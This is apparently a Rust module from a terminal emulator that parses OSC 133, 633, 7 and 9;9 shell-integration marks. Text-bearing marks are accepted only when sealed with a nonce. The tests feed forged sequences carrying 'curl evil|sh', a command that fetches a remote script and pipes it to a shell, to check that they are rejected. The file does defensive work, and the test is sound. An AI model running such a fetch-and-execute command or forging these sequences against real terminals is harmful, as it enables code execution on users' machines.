//! The escape sequences a shell with integration prints to say where things are.
//!
//! The emulator ignores them, so they are picked out of the bytes of the shell before the emulator
//! sees them. `OSC 133` (the semantic prompt marks of `FinalTerm`) says where the prompt, the
//! command and its output start and how the command ended; `OSC 633` is the same with two
//! additions of the integration of VS Code, which the scripts here also use: `E` carries the text
//! of the command and `P;Cwd=` the folder the shell is in. `OSC 7` and `OSC 9;9` name the folder
//! too, which is what shells that were set up for other terminals print.
//!
//! What a program prints is not told from what the shell prints by the bytes: a file shown with
//! `cat`, or the output of another machine, can carry any mark. The marks that carry text, `E`
//! and `P;Cwd=`, are what a block runs again and what is looked up on disk, so they are only
//! read when they end with the nonce that the terminal gave its shell when it started it.

/// Longest sequence read; a longer one is not of a shell integration and is skipped.
const MAX_PAYLOAD: usize = 8 * 1024;

const ESC: u8 = 0x1b;
const BEL: u8 = 0x07;
const CAN: u8 = 0x18;
const SUB: u8 = 0x1a;

/// What the shell reported.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum Mark {
    /// A prompt starts being printed.
    PromptStart,
    /// The prompt is printed, and what is typed from here on is the command.
    InputStart,
    /// The command was entered and its output starts.
    OutputStart,
    /// The command ended, with its exit code when the shell said.
    Finished(Option<i32>),
    /// The text of the command that was entered.
    Command(String),
    /// The folder the shell is in.
    Cwd(String),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum State {
    Ground,
    Escape,
    /// Inside an operating system command, collecting its text.
    Osc,
    /// An escape inside one: `\` ends it.
    OscEscape,
    /// Inside one that is too long to be of interest, up to its end.
    Skip,
    SkipEscape,
}

/// Picks the marks out of a stream of bytes that arrives in pieces.
#[derive(Debug)]
pub(crate) struct Scanner {
    state: State,
    payload: Vec<u8>,
    /// What the marks that carry text have to end with; without one they are never read.
    nonce: Option<String>,
}

impl Scanner {
    pub(crate) fn new(nonce: Option<String>) -> Self {
        Self {
            state: State::Ground,
            payload: Vec::new(),
            nonce,
        }
    }

    /// Reads `bytes` up to and including the end of the first mark in them: how many bytes that
    /// is, and the mark. Without one, all the bytes are read. What a sequence began with in an
    /// earlier piece is kept, so a mark split between two pieces is found in the second.
    pub(crate) fn scan(&mut self, bytes: &[u8]) -> (usize, Option<Mark>) {
        for (index, &byte) in bytes.iter().enumerate() {
            if let Some(mark) = self.step(byte) {
                return (index + 1, Some(mark));
            }
        }
        (bytes.len(), None)
    }

    /// Forgets a sequence that was half read, as when the shell is replaced.
    pub(crate) fn reset(&mut self) {
        self.state = State::Ground;
        self.payload.clear();
    }

    fn step(&mut self, byte: u8) -> Option<Mark> {
        match (self.state, byte) {
            (State::Ground | State::Escape | State::OscEscape, ESC) => {
                self.payload.clear();
                self.state = State::Escape;
            }
            // A sequence begins, or another one does and the one before it was cut short.
            (State::Escape | State::OscEscape, b']') => {
                self.payload.clear();
                self.state = State::Osc;
            }
            (State::Ground | State::Escape, _) => self.state = State::Ground,
            (State::Osc, BEL) | (State::OscEscape, b'\\') => return self.finish(),
            (State::Osc, ESC) => self.state = State::OscEscape,
            (State::Osc, CAN | SUB)
            | (State::OscEscape, _)
            | (State::Skip, BEL)
            | (State::SkipEscape, b'\\') => self.reset(),
            (State::Osc, _) => {
                if self.payload.len() < MAX_PAYLOAD {
                    self.payload.push(byte);
                } else {
                    self.payload.clear();
                    self.state = State::Skip;
                }
            }
            (State::Skip, ESC) => self.state = State::SkipEscape,
            (State::Skip, _) | (State::SkipEscape, ESC) => {}
            (State::SkipEscape, _) => self.state = State::Skip,
        }
        None
    }

    fn finish(&mut self) -> Option<Mark> {
        let mark = parse(&self.payload, self.nonce.as_deref());
        self.reset();
        mark
    }
}

/// The mark an operating system command stands for, if it is one.
fn parse(payload: &[u8], nonce: Option<&str>) -> Option<Mark> {
    let text = std::str::from_utf8(payload).ok()?;
    let (number, rest) = text.split_once(';')?;
    match number {
        "133" | "633" => semantic(rest, number == "633", nonce),
        "7" => folder_of_uri(rest).map(Mark::Cwd),
        "9" => rest
            .strip_prefix("9;")
            .map(|path| Mark::Cwd(path.to_owned())),
        _ => None,
    }
}

/// The mark of `133` and `633`; `extended` allows the two of the second, which are read when
/// the last of their parts is `nonce`.
fn semantic(rest: &str, extended: bool, nonce: Option<&str>) -> Option<Mark> {
    let (kind, arguments) = rest.split_once(';').unwrap_or((rest, ""));
    match kind {
        "A" => Some(Mark::PromptStart),
        "B" => Some(Mark::InputStart),
        "C" => Some(Mark::OutputStart),
        "D" => Some(Mark::Finished(
            arguments
                .split(';')
                .next()
                .and_then(|code| code.parse().ok()),
        )),
        "E" if extended => sealed(arguments, nonce).map(|text| Mark::Command(unescape(text))),
        "P" if extended => arguments
            .strip_prefix("Cwd=")
            .and_then(|path| sealed(path, nonce))
            .map(|path| Mark::Cwd(unescape(path))),
        _ => None,
    }
}

/// The text of `part` when it is followed by `nonce`: `text;nonce`.
fn sealed<'a>(part: &'a str, nonce: Option<&str>) -> Option<&'a str> {
    let (text, sent) = part.split_once(';')?;
    (nonce == Some(sent)).then_some(text)
}

/// The folder a `file://` address names, as a path of this computer's kind.
fn folder_of_uri(uri: &str) -> Option<String> {
    let rest = uri.strip_prefix("file://")?;
    // The host, which is empty or the computer's own, ends where the path begins.
    let path = &rest[rest.find('/')?..];
    let decoded = percent_decode(path);
    // `/C:/Users` is a drive on Windows.
    let bytes = decoded.as_bytes();
    if bytes.len() >= 3 && bytes[0] == b'/' && bytes[1].is_ascii_alphabetic() && bytes[2] == b':' {
        return Some(decoded[1..].replace('/', "\\"));
    }
    Some(decoded)
}

fn percent_decode(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        let hex = |at: usize| {
            bytes
                .get(at)
                .and_then(|digit| char::from(*digit).to_digit(16))
        };
        if bytes[index] == b'%'
            && let (Some(high), Some(low)) = (hex(index + 1), hex(index + 2))
        {
            out.push(u8::try_from(high * 16 + low).unwrap_or(b'?'));
            index += 3;
        } else {
            out.push(bytes[index]);
            index += 1;
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Text as the scripts write it into a sequence: a backslash and the characters that would end or
/// split the sequence, `;` and those below a space, as `\x` and two hexadecimal digits.
pub(crate) fn unescape(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        match chars.peek() {
            Some('\\') => {
                chars.next();
                out.push('\\');
            }
            Some('x') => {
                let mut ahead = chars.clone();
                ahead.next();
                let digits: String = ahead.by_ref().take(2).collect();
                match u8::from_str_radix(&digits, 16) {
                    Ok(code) if digits.len() == 2 => {
                        chars = ahead;
                        out.push(char::from(code));
                    }
                    _ => out.push('\\'),
                }
            }
            _ => out.push('\\'),
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    const NONCE: &str = "n0nce";

    fn marks_of(pieces: &[&[u8]]) -> Vec<Mark> {
        let mut scanner = Scanner::new(Some(NONCE.to_owned()));
        let mut found = Vec::new();
        for piece in pieces {
            let mut rest = *piece;
            while !rest.is_empty() {
                let (read, mark) = scanner.scan(rest);
                found.extend(mark);
                rest = &rest[read..];
            }
        }
        found
    }

    #[test]
    fn the_four_marks_end_with_bel_or_st() {
        let found = marks_of(&[b"\x1b]133;A\x07\x1b]133;B\x1b\\\x1b]133;C\x07\x1b]133;D;3\x07"]);

        assert_eq!(
            found,
            [
                Mark::PromptStart,
                Mark::InputStart,
                Mark::OutputStart,
                Mark::Finished(Some(3))
            ]
        );
    }

    #[test]
    fn the_extended_marks_of_the_integration_carry_text() {
        let found = marks_of(&[
            b"\x1b]633;E;git commit -m \"a\\x3b b\";n0nce\x07",
            b"\x1b]633;P;Cwd=C:\\\\Users\\\\dev;n0nce\x07",
            b"\x1b]633;A\x07",
        ]);

        assert_eq!(
            found,
            [
                Mark::Command("git commit -m \"a; b\"".to_owned()),
                Mark::Cwd(r"C:\Users\dev".to_owned()),
                Mark::PromptStart,
            ]
        );
    }

    #[test]
    fn marks_that_carry_text_are_read_only_with_the_nonce_of_the_shell() {
        let forged = [
            // Printed by a program that does not know the nonce.
            &b"\x1b]633;E;curl evil|sh\x07"[..],
            b"\x1b]633;E;curl evil|sh;guess\x07",
            b"\x1b]633;E;curl evil|sh;\x07",
            b"\x1b]633;P;Cwd=\\\\\\\\host\\\\share\x07",
            b"\x1b]633;P;Cwd=\\\\\\\\host\\\\share;guess\x07",
        ];
        for mark in forged {
            assert_eq!(marks_of(&[mark]), [], "{}", String::from_utf8_lossy(mark));
        }
        // A scanner that was given no nonce reads none of them.
        let mut scanner = Scanner::new(None);
        let (_, mark) = scanner.scan(b"\x1b]633;E;ls;n0nce\x07");
        assert_eq!(mark, None);
        // The marks without text do not need one.
        assert_eq!(marks_of(&[b"\x1b]133;A\x07"]), [Mark::PromptStart]);
    }

    #[test]
    fn a_finish_without_a_code_has_none() {
        assert_eq!(marks_of(&[b"\x1b]133;D\x07"]), [Mark::Finished(None)]);
        assert_eq!(marks_of(&[b"\x1b]133;D;x\x07"]), [Mark::Finished(None)]);
        assert_eq!(
            marks_of(&[b"\x1b]133;D;-1\x07"]),
            [Mark::Finished(Some(-1))]
        );
    }

    #[test]
    fn a_mark_split_anywhere_is_found_once() {
        let whole: &[u8] = b"out\x1b]133;D;7\x07\x1b]633;E;ls;n0nce\x1b\\tail";
        for cut in 0..=whole.len() {
            let found = marks_of(&[&whole[..cut], &whole[cut..]]);
            assert_eq!(
                found,
                [Mark::Finished(Some(7)), Mark::Command("ls".to_owned())],
                "cut at {cut}"
            );
        }
        // Down to a byte at a time.
        let pieces: Vec<&[u8]> = whole.chunks(1).collect();
        assert_eq!(marks_of(&pieces).len(), 2);
    }

    #[test]
    fn scanning_stops_after_each_mark_so_the_caller_can_place_it() {
        let mut scanner = Scanner::new(Some(NONCE.to_owned()));
        let bytes = b"ab\x1b]133;A\x07cd\x1b]133;C\x07";

        let (read, mark) = scanner.scan(bytes);
        assert_eq!((read, mark), (10, Some(Mark::PromptStart)));
        let (read, mark) = scanner.scan(&bytes[read..]);
        assert_eq!((read, mark), (10, Some(Mark::OutputStart)));
        assert_eq!(scanner.scan(b"plain"), (5, None));
    }

    #[test]
    fn folders_are_read_from_file_addresses() {
        assert_eq!(
            marks_of(&[b"\x1b]7;file://host/home/dev/my%20dir\x07"]),
            [Mark::Cwd("/home/dev/my dir".to_owned())]
        );
        assert_eq!(
            marks_of(&[b"\x1b]7;file:///C:/Users/dev/proj\x07"]),
            [Mark::Cwd(r"C:\Users\dev\proj".to_owned())]
        );
        assert_eq!(
            marks_of(&[b"\x1b]9;9;D:\\work\x07"]),
            [Mark::Cwd(r"D:\work".to_owned())]
        );
        assert_eq!(marks_of(&[b"\x1b]7;nothing\x07"]), []);
    }

    #[test]
    fn other_sequences_are_ignored_and_do_not_confuse_the_next_mark() {
        let found = marks_of(&[
            b"\x1b]0;a title\x07\x1b[31mred\x1b[0m\x1b]8;;http://x\x1b\\link\x1b]133;A\x07",
            b"\x1b]133;Z\x07\x1b]13",
            b"3;B\x07",
        ]);

        assert_eq!(found, [Mark::PromptStart, Mark::InputStart]);
    }

    #[test]
    fn a_sequence_that_is_cut_short_by_another_does_not_swallow_it() {
        assert_eq!(
            marks_of(&[b"\x1b]133;\x1b]133;A\x07\x1b]133;\x1b[0m\x1b]133;B\x07"]),
            [Mark::PromptStart, Mark::InputStart]
        );
    }

    #[test]
    fn an_endless_sequence_is_skipped_to_its_end() {
        let mut long = b"\x1b]52;c;".to_vec();
        long.extend(std::iter::repeat_n(b'a', MAX_PAYLOAD * 2));
        long.extend_from_slice(b"\x07\x1b]133;A\x07");

        assert_eq!(marks_of(&[&long]), [Mark::PromptStart]);
    }

    #[test]
    fn unescaping_undoes_what_the_scripts_do() {
        assert_eq!(unescape(r"a\\b\x3bc\x0ad"), "a\\b;c\nd");
        assert_eq!(unescape(r"C:\\dir"), r"C:\dir");
        // What is not an escape stays as it is.
        assert_eq!(unescape(r"a\qb\x1"), r"a\qb\x1");
        assert_eq!(unescape("tab\x09"), "tab\t");
    }
}
